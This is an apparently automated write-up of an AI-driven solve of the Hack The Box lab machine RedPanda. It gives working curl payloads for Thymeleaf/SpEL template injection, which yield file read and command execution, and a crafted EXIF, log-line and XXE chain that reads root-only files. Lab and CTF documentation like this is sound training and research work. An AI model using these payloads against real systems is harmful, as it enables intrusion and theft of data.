# RedPanda (HTB machine 481)

- **Difficulty** 41 (Easy), Linux
- **Started** 2026-11-27T07:26:30Z, IP `10.129.138.79`
- **ArTeX task** 111
- **User flag** `1603cb286fdc7c60a42c3e3da30e9b87` — accepted
- **Root flag** `fe07f3fa53a20ff16707fddaaa671deb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 90 blobs referencing `10.129.138.79`.
- ArTeX task `111`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Thymeleaf/SpEL server-side template injection in POST /search 'name' parameter (blacklist bypass with *{...}) gives arbitrary file read and command execution as woodenk. (finding #219, `ssti`)
  - **high** — Root privilege escalation: root-run credit-score LogParser follows a log URI into a JPEG whose EXIF Artist is path-traversed to an attacker XML, parsed with JDOM SAXBuilder (XXE) -> arbitrary file read as root (/root/root.txt). (finding #220, `xxe`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.79 (HTB "RedPanda"), port 8080/tcp HTTP — Spring Boot application "Red Panda Search" (panda_search-0.0.1-SNAPSHOT.jar, found under /opt/panda_search/target/). SSH on 22/tcp is open but was not the vector. (finding #219)
- Interface: POST /search, form parameter name. GET /search returns 405, so POST only. (finding #219)
- Same sink class is reachable wherever name/search text is rendered (the search result heading You searched for: ...). (finding #219)
- Identity of the exploited context: uid 1000 woodenk (woodenk:x:1000:1000:,,,:/home/woodenk:/bin/bash in /etc/passwd; artefacts created by the payloads were owned by woodenk). (finding #219)
- Host: 10.129.138.79 (HTB "RedPanda"), Linux. (finding #220)
- Vulnerable component: /opt/credit-score/LogParser/final/target/final-1.0-jar-with-dependencies.jar → com.logparser.App (parseLog, isImage, getArtist, addViewTo, main). (finding #220)
- Log input: /opt/panda_search/redpanda.log, written by com.panda_search.htb.panda_search.RequestInterceptor.afterCompletion from every request, running as sudo -u woodenk -g logs. (finding #220)
- Staging/output: /opt/panda_search/src/main/resources/static (URI base), /credits/<artist>_creds.xml. (finding #220)
- Entry vector used in this chain: POST http://10.129.138.79:8080/search name parameter (SpEL SSTI, finding 219) to write files and trigger the parser as woodenk; direct access as woodenk yields the same result. (finding #220)
- Parameters/fields abused: log field uri (index 3, split on | | ), User-Agent (must merely contain .jpg to pass isImage on the whole line), JPEG EXIF tag 0x013B (Artist). (finding #220)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #219 (high, `ssti`) — Thymeleaf/SpEL server-side template injection in POST /search 'name' parameter (blacklist bypass with *{...}) gives arbitrary file read and command execution as woodenk.**
- **Enumeration / affected scope:** (1) Asset: 10.129.138.79 (HTB "RedPanda"), port 8080/tcp HTTP — Spring Boot application "Red Panda Search" (panda_search-0.0.1-SNAPSHOT.jar, found under /opt/panda_search/target/). SSH on 22/tcp is open but was not the vector. (2) Interface: POST /search, form parameter name. GET /search returns 405, so POST only. (3) Same sink class is reachable wherever name/search text is rendered (the search result heading You searched for: ...). (4) Identity of the exploited context: uid 1000 woodenk (woodenk:x:1000:1000:,,,:/home/woodenk:/bin/bash in /etc/passwd; artefacts created by the payloads were owned by woodenk).
- **Attack path:** The Spring Boot app "Red Panda Search" on 10.129.138.79:8080 passes the name parameter of POST /search into the Thymeleaf expression engine, where it is evaluated as a Spring EL *selection expression* (*{...}). The only protection is a 4-character blacklist (% _ $ ~), which is trivially bypassed because Thymeleaf also evaluates *{...}. This gives unauthenticated arbitrary file read and OS command execution in the security context of the application process (uid 1000, woodenk).
- **Key reproduction steps:** (1) T='http://10.129.138.79:8080/search' # 0) sanity: GET is rejected, POST is the sink curl -s --noproxy '*' -G --data-urlencode 'name=${7*7}' "$T" # -> 405 Method Not Allowed # 1) arithmetic proof of template evaluation curl -s --noproxy '*' -X POST --data-urlencode 'name=*{7*7}' "$T" | grep searched # -> You searched for: 49 # 2) the "normal" payload is blocked curl -s --noproxy '*' -X POST --data-urlencode 'name=${7*7}' "$T" | grep searched # -> You searched for: Error occured: banned characters # 3) arbitrary file read curl -s --noproxy '*' -X POST --data-urlencode \ "name=*{new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/home/woodenk/user.txt')))}" "$T" | grep searched # -> You searched for: <hex omitted> # 4) OS command execution (staged through /tmp, then read back) curl -s --noproxy '*' -X POST --data-urlencode \ "name=*{T(java.
- **Outcome / measured impact:** 3 of 3 payload classes succeeded on the live target (arithmetic, file read, command execution); 0 of 3 were blocked after choosing *{...} over ${...}. Character-blacklist coverage measured on 21 candidate characters: 4 banned ($, _, %, ~) and 17 allowed ({ } * + . # @ ( ) ' " = & ; | plus alphanumerics such as T, 7) — i.e. 17/21 characters pass the filter. Files proven readable: /etc/passwd (full contents returned), /home/woodenk/user.txt (flag <hex omitted>), /opt/panda_search/src/... and /opt/credit-score/... (23,263-byte source dump). One command-execution call started pid=1122 (exitValue="not exited", i.e. detached) and produced a listing of all files under /opt on read-back. Basis: executed live against 10.129.138.79:8080 during this task.

**Finding #220 (high, `xxe`) — Root privilege escalation: root-run credit-score LogParser follows a log URI into a JPEG whose EXIF Artist is path-traversed to an attacker XML, parsed with JDOM SAXBuilder (XXE) -> arbitrary file read as root (/root/root.txt).**
- **Enumeration / affected scope:** (1) Host: 10.129.138.79 (HTB "RedPanda"), Linux. (2) Vulnerable component: /opt/credit-score/LogParser/final/target/final-1.0-jar-with-dependencies.jar → com.logparser.App (parseLog, isImage, getArtist, addViewTo, main). (3) Log input: /opt/panda_search/redpanda.log, written by com.panda_search.htb.panda_search.RequestInterceptor.afterCompletion from every request, running as sudo -u woodenk -g logs. (4) Staging/output: /opt/panda_search/src/main/resources/static (URI base), /credits/<artist>_creds.xml. (5) Entry vector used in this chain: POST http://10.129.138.79:8080/search name parameter (SpEL SSTI, finding 219) to write files and trigger the parser as woodenk; direct access as woodenk yields the same result. (6) Parameters/fields abused: log field uri (index 3, split on | | ), User-Agent (must merely contain .jpg to pass isImage on the whole line), JPEG EXIF tag 0x013B (Artist).
- **Attack path:** The credit-score LogParser (/opt/credit-score/LogParser/final/target/final-1.0-jar-with-dependencies.jar, class com.logparser.App), which is executed by root, consumes /opt/panda_search/redpanda.log — a file that the unprivileged woodenk app user can append to. The parser concatenates the log-line URI onto the webapp's static directory, opens whatever file that resolves to as a JPEG, reads its EXIF Artist tag, builds /credits/<artist>_creds.xml from it, and parses that XML with a default org.jdom2.input.sax.SAXBuilder (external entities enabled). Each of the three unsanitized hops (URI → static path, Artist → XML path, XML → parser) is path-traversable/attacker-controlled, so a crafted log line + JPEG + XML leads to arbitrary file read as root.
- **Key reproduction steps:** (1) Create a JPEG whose EXIF Artist (tag 0x013B) is a path that, after "/credits/" + artist + "_creds.xml", resolves to an attacker-writable file. Four ../ levels climb out of /credits: Artist = ../../../../run/lock/mal → /run/lock/mal_creds.xml. Write the JPEG bytes to /run/lock/evilimg (any extensionless name works). (2) Write /run/lock/mal_creds.xml with an external entity pointing at the root-only file, and make its <image><uri> equal to the URI that will appear in the log line: <?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE credits [<!ENTITY xxe SYSTEM "file:///root/root.txt">]> <credits><totalviews>1</totalviews><image><uri>/../../../../../../run/lock/evilimg</uri><views>1</views><artist>&xxe;</artist></image></credits> (3) Append a log line to /opt/panda_search/redpanda.log. The URI traverses from static/ to /run/lock/evilimg; the User-Agent only has to contain .jpg to satisfy isImage(line): 200 | | 1.1.1.1 | | x.jpg | | /../../../../../../run/lock/evilimg (4) Wait for the root scheduled parser run (observed interval well under a minute). It resolves the URI, reads Artist, opens /run/lock/mal_creds.xml, and SAXBuilder.build() expands &xxe;, substituting the contents of /root/root.txt into <artist>, then writes the document back. (5) Read /run/lock/mal_creds.xml → <artist><hex omitted></artist> (root flag).
- **Outcome / measured impact:** 1 of 1 crafted URI→EXIF→XML chains was executed by the root scheduled job and returned root-only content; two consecutive root parser cycles were observed rewriting the attacker XML (totalviews 1 → 2, views 1 → 2), i.e. repeatable. Privilege boundary measured A/B: the same malicious chain run manually as woodenk produced Artist: ../../../../run/lock/mal followed by java.io.FileNotFoundException: /root/root.txt (Permission denied); the identical chain executed by root returned the 32-hex-char flag in <artist> — a direct before/after contrast (1 user run denied / 1 root run succeeded). Files reachable: 1 root-only file targeted (/root/root.txt) and 1 non-root-writable staging directory used (/run/lock, confirmed WRITABLE for woodenk), after /tmp was ruled out because a cleanup job deletes /tmp/*.xml. Proof basis: executed live against 10.129.138.79 (parser jar run directly as woodenk for the denial half; root cron for the successful half).

### Privilege escalation

- **Finding #220 (high) — Root privilege escalation: root-run credit-score LogParser follows a log URI into a JPEG whose EXIF Artist is path-traversed to an attacker XML, parsed with JDOM SAXBuilder (XXE) -> arbitrary file read as root (/root/root.txt).:** The credit-score LogParser (/opt/credit-score/LogParser/final/target/final-1.0-jar-with-dependencies.jar, class com.logparser.App), which is executed by root, consumes /opt/panda_search/redpanda.log — a file that the unprivileged woodenk app user can append to. The parser concatenates the log-line URI onto the webapp's static directory, opens whatever file that resolves to as a JPEG, reads its EXIF Artist tag, builds /credits/<artist>_creds.xml from it, and parses that XML with a default org.jdom2.input.sax.SAXBuilder (external entities enabled). Each of the three unsanitized hops (URI → static path, Artist → XML path, XML → parser) is path-traversable/attacker-controlled, so a crafted log line + JPEG + XML leads to arbitrary file read as root.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 481).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=111` has status `done`, completed `2026-11-27T07:45:09.652815+00:00`.
- Findings recorded for this task: 2 (finding IDs #219, #220).

### Source references

- Queue entry: `notes/queue.json` (id 481, slug `redpanda-481`, state `solved`, retired `true`).
- Task record: `data/tasks/111/` (15 files; task name `HTB RedPanda (10.129.138.79)`).
- Local ARTEX task DB findings: #219, #220.
- Captured transcripts: `data/transcripts/conv-220.jsonl`, `data/transcripts/conv-221.jsonl`, `data/transcripts/exp111-planner.jsonl`, `data/transcripts/exp111-worker-i1447.jsonl`, `data/transcripts/exp111-worker-i1454.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 90 blobs referencing `10.129.138.79`.
- Historical ARTEX run log: `.work/logs/box-481.log` (main checkout).
